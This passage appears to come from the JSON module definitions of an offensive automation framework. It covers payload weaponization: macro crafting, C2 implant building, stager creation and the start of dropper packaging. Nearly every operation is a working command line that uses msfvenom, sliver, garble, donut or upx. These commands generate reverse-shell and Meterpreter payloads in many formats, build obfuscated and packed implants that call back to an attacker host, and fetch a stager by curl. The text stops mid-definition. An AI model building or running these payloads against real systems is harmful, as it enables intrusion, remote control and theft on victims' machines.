          "label": "Artifact Inventory",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_binary_weaponization_artifact_inventory_ls.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "template",
              "type": "text",
              "required": false,
              "default": "",
              "help": "template"
            }
          ],
          "runner": "script",
          "binary": "ls",
          "args": [
            "-la",
            "."
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.macro-crafting",
      "phase": "payload",
      "label": "MACRO CRAFTING",
      "summary": "Generate macro enabled documents and script droppers for payload delivery",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "lhost",
          "type": "target",
          "required": true
        },
        {
          "key": "lport",
          "type": "port",
          "required": true
        },
        {
          "key": "payload",
          "type": "path",
          "required": false,
          "default": "{artifacts}/macro.bas"
        }
      ],
      "operations": [
        {
          "name": "VBA EXE Macro",
          "label": "VBA EXE Macro",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_vba_exe_macro_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "vba-exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "VBA Script",
          "label": "VBA Script",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_vba_script_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "vba"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HTA Payload",
          "label": "HTA Payload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_hta_payload_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "hta-psh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "JS Wscript Payload",
          "label": "JS Wscript Payload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_js_wscript_payload_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "js-le"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Format VBA Macro List",
          "label": "Format VBA Macro List",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_format_vba_macro_list_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "--help"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "PS Base64 Dropper",
          "label": "PS Base64 Dropper",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_ps_base64_dropper_base64.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "base64",
          "args": [
            "-w0",
            "rev.ps1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Dropper Stub Write",
          "label": "Dropper Stub Write",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_dropper_stub_write_echo.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "echo",
          "args": [
            "-e",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Macro Mitigation Check",
          "label": "Macro Mitigation Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_macro_mitigation_check_python3.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "build_macro.py",
            "--explain"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Macro Assembler",
          "label": "Macro Assembler",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_macro_assembler_python3.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "build_macro.py",
            "--lhost",
            "{lhost}",
            "--lport",
            "{lport}",
            "--format",
            "vba",
            "--out",
            "{artifacts}/macro.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Document Verify",
          "label": "Document Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_document_verify_file.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/macro.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Document Metadata Sweep",
          "label": "Document Metadata Sweep",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_macro_crafting_document_metadata_sweep_exiftool.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            }
          ],
          "runner": "script",
          "binary": "exiftool",
          "args": [
            "{artifacts}/macro.bas"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.implant-building",
      "phase": "payload",
      "label": "IMPLANT BUILDING",
      "summary": "Compile C2 implants with configurable transport and format",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "c2host",
          "type": "target",
          "required": true
        },
        {
          "key": "c2port",
          "type": "port",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "MTLS Implant",
          "label": "MTLS Implant",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_mtls_implant_sliver.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "generate",
            "--mtls",
            "{c2host}:{c2port}",
            "--os",
            "windows",
            "--arch",
            "amd64",
            "--format",
            "exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HTTP Implant",
          "label": "HTTP Implant",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_http_implant_sliver.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "generate",
            "--http",
            "{c2host}:{c2port}",
            "--os",
            "linux",
            "--arch",
            "amd64",
            "--format",
            "elf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DNS Implant",
          "label": "DNS Implant",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_dns_implant_sliver.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "generate",
            "--dns",
            "{c2host}",
            "--os",
            "windows",
            "--format",
            "exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shellcode Implant",
          "label": "Shellcode Implant",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_shellcode_implant_sliver.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "generate",
            "--mtls",
            "{c2host}:{c2port}",
            "--format",
            "shellcode"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Obfuscated Implant",
          "label": "Obfuscated Implant",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_obfuscated_implant_sliver.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "generate",
            "--mtls",
            "{c2host}:{c2port}",
            "--os",
            "windows",
            "-o",
            "{artifacts}/sliver_implant.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Implant List",
          "label": "Implant List",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_implant_list_sliver.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "implants"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Source Build Implant",
          "label": "Source Build Implant",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_source_build_implant_go.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "go",
          "args": [
            "build",
            "-ldflags",
            "-s -w",
            "-trimpath",
            "-o",
            "{artifacts}/implant",
            "implant.go"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Obfuscated Build",
          "label": "Obfuscated Build",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_obfuscated_build_garble.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "garble",
          "args": [
            "-literals",
            "-tiny",
            "build",
            "-o",
            "{artifacts}/implant_obf",
            "implant.go"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Implant Verify",
          "label": "Implant Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_implant_verify_file.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/implant"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Implant Fingerprint",
          "label": "Implant Fingerprint",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_implant_fingerprint_sha256sum.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/implant"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Implant Pack",
          "label": "Implant Pack",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_implant_building_implant_pack_upx.txt",
          "inputs": [
            {
              "key": "c2host",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2host"
            },
            {
              "key": "c2port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "c2port"
            }
          ],
          "runner": "script",
          "binary": "upx",
          "args": [
            "--best",
            "{artifacts}/implant"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.stager-creation",
      "phase": "payload",
      "label": "STAGER CREATION",
      "summary": "Produce staged loaders that fetch and execute a second stage",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "lhost",
          "type": "target",
          "required": true
        },
        {
          "key": "lport",
          "type": "port",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "EXE Stager",
          "label": "EXE Stager",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_exe_stager_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "exe",
            "-o",
            "{artifacts}/stager.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DLL Stager",
          "label": "DLL Stager",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_dll_stager_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_https",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "dll",
            "-o",
            "{artifacts}/stager.dll"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "PowerShell Stager",
          "label": "PowerShell Stager",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_powershell_stager_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "psh",
            "-o",
            "{artifacts}/stager.ps1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "ASPX Stager",
          "label": "ASPX Stager",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_aspx_stager_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "aspx",
            "-o",
            "{artifacts}/stager.aspx"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "WAR Stager",
          "label": "WAR Stager",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_war_stager_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "java/jsp_shell_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "war",
            "-o",
            "{artifacts}/stager.war"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "PHP Stager",
          "label": "PHP Stager",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_php_stager_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "php/reverse_php",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "raw",
            "-o",
            "{artifacts}/stager.php"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Python Stager",
          "label": "Python Stager",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_python_stager_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "python/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "raw",
            "-o",
            "{artifacts}/stager.py"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shellcode Stager",
          "label": "Shellcode Stager",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_shellcode_stager_donut.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "donut",
          "args": [
            "-f",
            "1",
            "-e",
            "3",
            "-o",
            "{artifacts}/stager.bin",
            "{artifacts}/stager.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Staged Meterpreter",
          "label": "Staged Meterpreter",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_staged_meterpreter_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter/reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "raw",
            "-o",
            "{artifacts}/stage.bin"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Stageless Meterpreter",
          "label": "Stageless Meterpreter",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_stageless_meterpreter_msfvenom.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "msfvenom",
          "args": [
            "-p",
            "windows/x64/meterpreter_reverse_tcp",
            "LHOST={lhost}",
            "LPORT={lport}",
            "-f",
            "exe",
            "-o",
            "{artifacts}/stageless.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Stager URL Render",
          "label": "Stager URL Render",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_stager_url_render_curl.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "http://{lhost}:{lport}/stager.ps1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Stager Verify",
          "label": "Stager Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_stager_creation_stager_verify_file.txt",
          "inputs": [
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/stager.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.dropper-packaging",
      "phase": "payload",
      "label": "DROPPER PACKAGING",
      "summary": "Package payloads into droppers and self extracting wrappers",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": true
        },
        {
          "key": "lhost",
          "type": "target",
          "required": true
        },
        {
          "key": "lport",
          "type": "port",
          "required": true
        }
      ],
